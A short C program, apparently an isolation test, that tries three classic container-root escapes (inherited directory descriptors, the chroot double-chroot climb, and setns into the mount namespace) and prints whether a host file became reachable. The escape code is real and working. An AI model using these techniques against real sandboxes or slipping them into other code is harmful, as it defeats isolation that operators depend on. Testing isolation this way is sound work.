/* Tries the classic ways out of a container's root and reports whether a
   file outside it (argv[1], a host path) became reachable. Prints ESCAPED or
   CONTAINED. Only looks; changes nothing outside its own root. */
#define _GNU_SOURCE
#include <fcntl.h>
#include <sched.h>
#include <stdio.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

int main(int argc, char **argv) {
  if (argc < 2) return 2;
  const char *marker = argv[1];
  /* 0. An inherited descriptor of a directory outside the root: climb from
     it and look for the marker by its path relative to the host's root. */
  if (marker[0] == '/' && strlen(marker) > 1) {
    for (int fd = 3; fd < 1024; ++fd) {
      struct stat st;
      if (fstat(fd, &st) != 0 || !S_ISDIR(st.st_mode) || fchdir(fd) != 0) continue;
      for (int i = 0; i < 128; ++i) (void)chdir("..");
      if (access(marker + 1, F_OK) == 0) { puts("ESCAPED descriptor"); return 0; }
    }
    (void)chdir("/");
  }
  /* 1. chroot into a subdirectory and climb past the root. */
  mkdir("/tmp", 01777);
  mkdir("/tmp/escape", 0700);
  if (chroot("/tmp/escape") == 0) {
    for (int i = 0; i < 128; ++i) (void)chdir("..");
    (void)chroot(".");
  }
  if (access(marker, F_OK) == 0) { puts("ESCAPED chroot"); return 0; }
  /* 2. Re-enter this mount namespace, which resets the root to its root. */
  int ns = open("/proc/self/ns/mnt", O_RDONLY | O_CLOEXEC);
  if (ns >= 0 && setns(ns, CLONE_NEWNS) == 0) {
    (void)chdir("/");
    if (access(marker, F_OK) == 0) { puts("ESCAPED setns"); return 0; }
  }
  puts("CONTAINED");
  return 0;
}
